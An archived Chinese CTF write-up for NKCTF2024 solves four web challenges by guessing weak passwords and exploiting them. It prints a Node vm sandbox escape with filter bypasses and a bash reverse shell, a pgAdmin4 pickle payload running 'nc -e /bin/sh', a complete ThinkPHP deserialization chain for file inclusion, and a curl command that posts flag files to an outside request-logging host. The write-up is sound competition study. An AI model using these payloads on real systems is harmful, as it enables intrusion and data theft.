---
title: NKCTF2024
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/03/25/NKCTF2024
published_at: '2024-03-25'
archived_at: '2026-12-28'
category: 10-ctf-writeups
tags:
- WPs
summary: 'my first cmshttps://avd.aliyun.com/detail?id=AVD-2024-27622 弱口令登录 username : admin password : Admin123 登录进去后： 全世界最简单的CTF给了/secret源码
  1234567891011121314151617181...'
license: 版权归原作者所有
content_hash: sha256:9479e78323f0737a359a229a544441af9a6d499d184abb50c983855b75523850
---

> **原文标题**：NKCTF2024
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/03/25/NKCTF2024>
> **发布日期**：2024-03-25 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# my first cms

<https://avd.aliyun.com/detail?id=AVD-2024-27622>

弱口令登录

username : admin

password : Admin123

登录进去后：

![图片.png](./images/01.webp)

# 全世界最简单的CTF

给了/secret源码

```javascript
const express = require('express');
const bodyParser = require('body-parser');
const app = express();
const fs = require("fs");
const path = require('path');
const vm = require("vm");

app
  .use(bodyParser.json())
  .set('views', path.join(__dirname, 'views'))
  .use(express.static(path.join(__dirname, '/public')))

app.get('/', function (req, res){
  res.sendFile(__dirname + '/public/home.html');
})

function waf(code) {
  let pattern = /(process|\[.*?\]|exec|spawn|Buffer|\\|\+|concat|eval|Function)/g;
  if(code.match(pattern)){
    throw new Error("what can I say? hacker out!!");
  }
}

app.post('/', function (req, res){
  let code = req.body.code;
  let sandbox = Object.create(null);
  let context = vm.createContext(sandbox);
  try {
    waf(code)
    let result = vm.runInContext(code, context);
    console.log(result);
  } catch (e){
    console.log(e.message);
    require('./hack');
  }
})

app.get('/secret', function (req, res){
  if(process.__filename == null) {
    let content = fs.readFileSync(__filename, "utf-8");
    return res.send(content);
  } else {
    let content = fs.readFileSync(process.__filename, "utf-8");
    return res.send(content);
  }
})

app.listen(3000, ()=>{
  console.log("listen on 3000");
})
```

注意第25行开始的，很明显的vm沙箱逃逸。

[https://xz.aliyun.com/t/11859?time__1311=mqmx0DBD9DyDuBYD%2FQbiQQLpDfhxAOiqhiD&alichlgref=https%3A%2F%2Fwww.bing.com%2F#toc-3](https://xz.aliyun.com/t/11859?time__1311=mqmx0DBD9DyDuBYD/QbiQQLpDfhxAOiqhiD&alichlgref=https://www.bing.com/#toc-3)

```javascript
throw new Proxy({}, {
        get: function(){
            const cc = arguments.callee.caller;
            const p = (cc.constructor.constructor('return process'))();
            return p.mainModule.require('child_process').execSync("bash -c 'bash -i >& /dev/tcp/ip/port 0>&1'").toString();
        }
    })
```

这道题没回显，所以我们需要反弹shell，拿这个payload去打，剩下的是绕过过滤，这里过滤了我们需要的exec、process

对于process，他正则匹配没有i 也就是对大小写不敏感 我们可以通过js里面的 toLowerCase()绕过

```vhdl
'return process'变成'return Process'.toLowerCase();
```

最难的是exec绕过，这个东西不是字符串，而是方法，所以我们并不能像之前两种方式绕过，我们选择 Reflect.get 方法绕过

推一篇文章nodejs的命令执行绕过的

<https://www.anquanke.com/post/id/237032>

![图片.png](./images/02.webp)

![图片.png](./images/03.webp)

简单点就是**Reflect.get(a,b)=a[b]**

```javascript
throw new Proxy({}, {
        get: function(){
            const cc = arguments.callee.caller;
            const g = (cc.constructor.constructor('return global'))();   //拿到所有函数
            const p = Reflect.get(g, Reflect.ownKeys(g).find(x=>x.includes('pro'))).mainModule.require(String.fromCharCode(99,104,105,108,100,95,112,114,111,99,101,115,115));//编码绕过构造process.mainModule.require('child_process')
            return Reflect.get(p, Reflect.ownKeys(p).find(x=>x.includes('exe')))("bash -c 'bash -i >& /dev/tcp/ip/port 0>&1'").toString();//构造exec函数
        }
    })
```

![图片.png](./images/04.webp)

# attack_tacooooo

又要猜密码

给了帐号是[tacooooo@qq.com](mailto:tacooooo@qq.com)，我怎么知道密码是多少，这还不是弱口令，纯猜，密码是tacooooo

登录进去后查看版本 pgAdmin4 8.3

直接去找漏洞，翻cve

<https://www.shielder.com/advisories/pgadmin-path-traversal_leads_to_unsafe_deserialization_and_rce/>

![图片.png](./images/05.webp)

![图片.png](./images/06.webp)

![图片.png](./images/07.webp)

![图片.png](./images/08.webp)

脚本也给了，我们稍微改改

```python
import struct

def produce_pickle_bytes(platform, cmd):
    b = b'\x80\x04\x95'
    b += struct.pack('L', 22 + len(platform) + len(cmd))
    b += b'\x8c' + struct.pack('b', len(platform)) + platform.encode()
    b += b'\x94\x8c\x06system\x94\x93\x94'
    b += b'\x8c' + struct.pack('b', len(cmd)) + cmd.encode()
    b += b'\x94\x85\x94R\x94.'
    print(b)
    return b

if __name__ == '__main__':
    with open('posix.pickle', 'wb') as f:
        f.write(produce_pickle_bytes('posix', f"nc ip port -e /bin/sh"))
```

把运行脚本得到的pickle文件上传

![图片.png](./images/09.webp)

![图片.png](./images/10.webp)

注意这里是绝对路径

/var/lib/pgadmin/storage/tacooooo_qq.com/posix.pickle!a

更换cookie之后监听端口，拿到shell结果半天找不到flag，最后在/proc/1/environ里才找到flag

![图片.png](./images/11.webp)

# 用过就是熟悉

下载源码，在db.sql的938行，找到登录密码：!@!@!@!@NKCTFChu0

![图片.png](./images/12.webp)

登录进去后发现回收站里有个文件，我们恢复了。

![图片.png](./images/13.webp)

打开后发现这个文件是一个木马：

![图片.png](./images/14.webp)

那我们一个尝试文件包含它，然后执行命令。

### 下面开始审计源码：

登陆页面源码在/app/controller/user/include.class.php

在loginSubmit方法里有这么一句：

![图片.png](./images/15.webp)

这里他说的tp是thinkphp的意思，然后在这里有个反序列化的点，那么我们肯定就需要构造反序列化链条攻击了。

thinkphp链子开头一般是__destruct，直接全局搜索一下：

![图片.png](./images/16.webp)

发现有三个，而前两个的__destruct()无法成功构成链子，只有第三个可以：

![图片.png](./images/17.webp)

根据p2zhh师傅的提示，这个链子跟thinkphp5.0.24反序列化漏洞很像。

<https://www.freebuf.com/articles/web/284091.html>

这里的close()为关闭文件的方法，没有利用点，而removeFiles()中有个数组可以触发__toString

全局搜素__toString，根据文章的提示，会到这里

![图片.png](./images/18.webp)

跟进toJson

![图片.png](./images/19.webp)

跟进toArray()

![图片.png](./images/20.webp)

![图片.png](./images/21.webp)

因为$items是受保护的属性，所以这里toArray()可以触发__get方法。

![图片.png](./images/22.webp)

这里的data是我们可控的。这里Loginsubmit方法不存在，所以我们就能调用__call方法 这里我们找到两个__call方法：

在Config.php中，这个__call能进行文件包含。

![图片.png](./images/23.webp)

先放poc：

```php
<?php
namespace think\process\pipes;
use think\Collection;              //在链子起点Windows.php页面找到依赖，也写到这里，相当于包含其他文件，因为我们这里是跨文件的链条。

class Pipes{                     //windows类的父类，不要会报错
}

class Windows extends Pipes{             //windows类的起点。
  private $files = [];                  //这里是数组。

  function __construct(){
    $this->files = [new Collection()];//触发Collection类里的__toString()->toJson()->toArray()
  }
}

namespace think;                     //不写会报错
class Collection{
  protected $items = [];
  public function  __construct(){
    $this->items=new View();              //触发view类里的__get()
  }
}

namespace think;
class Config{                          //包含文件__call方法所属的类
}

class View{
  public $engine=array("name"=>"data/files/shell");          //include("./".$arguments[0]['name']);是根据当前目录来的。
  protected $data = [];
  function __construct(){
    $this->data['Loginout']=new config();         //config类里的__call方法
  }
}

use think\process\pipes\Windows;         //不写会报错
echo base64_encode(serialize(new Windows()));
```

得到payload后开始执行命令：

![图片.png](./images/24.webp)

这道题好像是无回显。

经过测试，好像没有bash和nc，反弹shell行不通，可能这道题不出网，那么就curl+DNS外带。

在线dns网站：<https://requestrepo.com/#/requests>

```autohotkey
system("curl -X POST --data `cat%20/f*` http://b62zii2y.requestrepo.com");
```

![图片.png](./images/25.webp)

![图片.png](./images/26.webp)

![图片.png](./images/27.webp)

最后一个题不错，其他题挺水的
